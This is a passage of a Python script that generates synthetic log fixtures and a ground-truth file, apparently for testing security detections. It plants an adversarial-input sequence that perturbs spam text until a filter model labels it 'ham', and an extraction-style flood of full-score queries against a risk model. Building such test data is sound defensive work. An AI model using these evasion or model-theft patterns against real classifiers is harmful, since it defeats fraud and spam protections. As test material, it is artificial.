    # ---- PLANT: adversarial input (a trial key perturbs one spam text until the filter says "ham")
    base = "urgent: claim your prize voucher today, reply with your account number"
    swaps = [("o", "0"), ("i", "1"), ("a", "4"), ("e", "3"), (" ", "  "), ("u", "v")]
    text = base
    for k in range(40):
        old, new = swaps[k % len(swaps)]
        pos = text.find(old)
        text = text[:pos] + new + text[pos + len(old):] if pos >= 0 and k % 5 else base[: 60 + k % 9] + text[60 + k % 9:]
        conf = round(0.62 - 0.006 * k, 2)
        b.add("inference", at(16, 0, k * 12), plant="adversarial_input", api_key="key_trial_7731",
              client_ip="203.0.113.195", model="spam-filter-v2", input_text=text, return_scores=True,
              prediction="spam" if k % 3 else "ham", confidence=conf, status=200)
    # ---- PLANT (model theft, API half): extraction-style querying of the risk model with full scores
    for k in range(600):
        b.add("inference", at(20, 0, int(k * 5)), plant="model_theft", api_key="key_partner_risk",
              client_ip="203.0.113.190", model="risk-model-v5",
              input_text=f"amount={50 + (k * 97) % 9950};country=X{'ABCDEFGH'[k % 8]};merchant=m{k % 40};hour={k % 24}",
              return_scores=True, prediction="fraud" if k % 4 == 0 else "ok",
              confidence=round(0.80 + (k % 20) / 100, 2), status=200)


def build() -> tuple[dict[str, list[dict]], dict[str, dict]]:
    b = Builder()
    for gen in (gen_idp, gen_helpdesk, gen_email, gen_edr, gen_dns, gen_netflow, gen_waf, gen_api, gen_cloud,
                gen_edge, gen_ci, gen_agent, gen_dlp, gen_db,
                gen_ext_idp, gen_ext_edr, gen_ext_netflow, gen_ext_email, gen_ext_finance, gen_ext_mlops,
                gen_ext_inference):
        gen(b)
    return b.finish()


def render() -> dict[str, str]:
    """File name -> file text, exactly as written to fixtures/."""
    datasets, truth = build()
    files = {SOURCES[src][0]: "".join(json.dumps(ev, sort_keys=False) + "\n" for ev in evs)
             for src, evs in datasets.items()}
    files["ground_truth.json"] = json.dumps(truth, indent=1) + "\n"
    return files


def main() -> None:
    FIXTURES.mkdir(exist_ok=True)
    for name, text in render().items():
        (FIXTURES / name).write_text(text, encoding="utf-8", newline="\n")
    datasets, truth = build()
    total = sum(len(v) for v in datasets.values())
    print(f"wrote {len(datasets)} log sources, {total} events, {len(truth)} planted scenarios -> {FIXTURES}")


if __name__ == "__main__":
    main()
